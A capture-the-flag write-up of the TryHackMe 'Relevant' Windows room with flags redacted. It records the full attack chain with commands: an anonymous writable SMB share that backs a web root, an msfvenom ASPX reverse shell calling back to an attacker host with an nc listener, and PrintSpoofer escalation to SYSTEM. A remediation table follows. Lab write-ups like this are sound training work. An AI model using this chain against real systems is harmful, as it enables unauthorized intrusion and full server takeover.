# TryHackMe — Relevant

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Windows Server 2016
**Skills:** Anonymous SMB share enumeration, SMB-to-web content reflection, ASPX reverse shell upload, `SeImpersonatePrivilege` abuse (PrintSpoofer)

> This writeup redacts flag-equivalent values, keeping the method visible without handing over the room's answers directly.

## Summary

Relevant is a medium-rated, deliberately black-box-style Windows room. An anonymously accessible SMB share happens to be the exact same directory served by a secondary, undocumented web server on a high port — meaning anything uploaded to the share instantly becomes web-accessible and executable as an ASPX page. This is used to drop a reverse shell, landing a foothold as the IIS application pool identity. That identity holds `SeImpersonatePrivilege`, a well-known local privilege escalation vector exploited directly with PrintSpoofer to reach `NT AUTHORITY\SYSTEM`.

## Enumeration

### Nmap

The scan identified two HTTP services:

```
80/tcp    open  http   (default IIS page)
49663/tcp open  http   (empty response)
3389/tcp  open  ms-wbt-server
445/tcp   open  microsoft-ds
```

### SMB Share Enumeration

```bash
smbclient -L \\\\10.10.241.105\\
```

Alongside the default administrative shares, a non-default share was present:

```
nt4wrksv
```

Connecting to it anonymously succeeded:

```bash
smbclient \\\\10.10.241.105\\nt4wrksv
```

The share was both **readable and writable** with no authentication at all.

### Correlating the Share with the Mystery Web Server

A test file was uploaded to the share and then requested directly from the previously "empty" web server on port 49663:

```
put test.txt
```
```
http://10.10.241.105:49663/nt4wrksv/test.txt
```

The file was retrieved successfully — confirming that port 49663 was in fact serving the **exact same directory** as the `nt4wrksv` SMB share (a secondary IIS site rooted at that path, likely `C:\inetpub\wwwroot\nt4wrksv`). Since the share accepts arbitrary uploads and the web server executes ASP.NET content from the same location, this combination is directly exploitable for remote code execution.

## Initial Access

### Uploading an ASPX Reverse Shell

A Windows reverse shell payload was generated in ASPX format (matching the IIS/ASP.NET backend):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker-ip> LPORT=53 -f aspx -o rev.aspx
```

It was uploaded to the share:

```bash
smbclient \\\\10.10.241.105\\nt4wrksv
put rev.aspx
```

With a listener running:

```bash
nc -nlvp 53
```

The payload was triggered simply by requesting it through a browser (ASP.NET executes `.aspx` pages server-side on request):

```
http://10.10.241.105:49663/nt4wrksv/rev.aspx
```

This returned a reverse shell, running as the **IIS application pool identity** (`iis apppool\defaultapppool`).

## Privilege Escalation

### Discovering `SeImpersonatePrivilege`

```cmd
whoami /priv
```

```
SeImpersonatePrivilege        Impersonate a client after authentication   Enabled
SeCreateGlobalPrivilege       Create global objects                       Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                    Enabled
```

`SeImpersonatePrivilege` being **enabled** is a well-known local privilege escalation primitive on Windows: it is commonly granted to service accounts (including IIS application pool identities) so they can impersonate the identity of clients making requests to them — but it can be abused with "Potato"-family exploits (or more modern tools like **PrintSpoofer**, used here) to coerce a SYSTEM-level service into authenticating to an attacker-controlled named pipe, which is then impersonated to spawn a SYSTEM process.

### Exploitation — PrintSpoofer

PrintSpoofer was downloaded on the attacker machine and hosted via a local web server, then uploaded to the target the same way as the initial shell — via the writable SMB share:

```bash
python3 -m http.server 80
```

```
smbclient \\\\10.10.241.105\\nt4wrksv
put PrintSpoofer.exe
```

From the reverse shell, navigating to the share's local filesystem path and running the tool:

```cmd
PrintSpoofer.exe -i -c cmd
```

This abused the Print Spooler service's ability to be coerced into connecting back to an attacker-controlled named pipe under `SeImpersonatePrivilege`, allowing the resulting connection to be impersonated and spawning a new `cmd.exe` process running as **`NT AUTHORITY\SYSTEM`**.

Confirming the escalation and retrieving the final flag from the Administrator's desktop completed the room.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous, writable SMB share | A custom SMB share allowed anonymous read/write access with no authentication | Disable anonymous/guest SMB access; apply least-privilege ACLs on all shares, especially any that back a web-accessible directory |
| SMB share directly backing a web-executable directory | The same filesystem path was both an SMB share and an IIS web root, meaning any file uploaded via SMB became remotely executable via HTTP | Never co-locate a writable file share with a web server's document root; if file transfer and web hosting must coexist, use strictly separated, non-overlapping directories |
| `SeImpersonatePrivilege` enabled on the IIS service identity | A default/standard privilege assignment for IIS application pool identities is directly abusable for local privilege escalation when combined with tools like PrintSpoofer | Apply the latest Windows patches mitigating known Potato-style exploits; run application pools with the most restrictive identity/privilege set that still satisfies functional requirements; monitor for anomalous named pipe creation/Print Spooler service abuse |

## Tools Used

- `nmap` — port/service scanning
- `smbclient` — anonymous SMB share enumeration and file upload
- `msfvenom` — ASPX reverse shell payload generation
- `netcat` — reverse shell listener
- PrintSpoofer — `SeImpersonatePrivilege` abuse for SYSTEM-level privilege escalation
